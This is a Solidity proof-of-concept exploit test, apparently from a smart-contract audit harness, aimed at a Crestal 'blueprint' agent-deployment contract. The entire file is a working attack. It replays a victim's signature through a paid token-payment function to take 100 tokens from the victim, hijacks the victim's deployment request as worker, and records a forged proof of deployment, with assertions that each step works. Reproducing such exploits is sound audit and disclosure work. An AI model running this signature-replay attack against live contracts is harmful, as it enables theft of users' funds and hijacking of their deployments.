// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9003_L10b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss_amount", 100e18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _protocol(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        _setupPayment(victim);

        bytes32 pid = keccak256(bytes("l01-victim-project"));
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pk, pid, proposal, url);

        uint256 balBefore = mockToken.balanceOf(victim);

        // Attacker replays the victim's free-deployment signature through the
        // PAID createAgentWithTokenWithSig path (same digest, tokenAddress unbound)
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), sig
        );

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, 100e18, "victim did not pay via signature replay");

        // Attacker hijacks the deployment request as worker
        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(pid, requestID);
        assertTrue(accepted, "attacker could not hijack deployment request");

        // Attacker submits forged proof against the victim's request
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, requestID, "forgedProof");
        assertEq(blueprint.getDeploymentProof(requestID), "forgedProof", "forged proof not recorded");
    }

    function _setupPayment(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
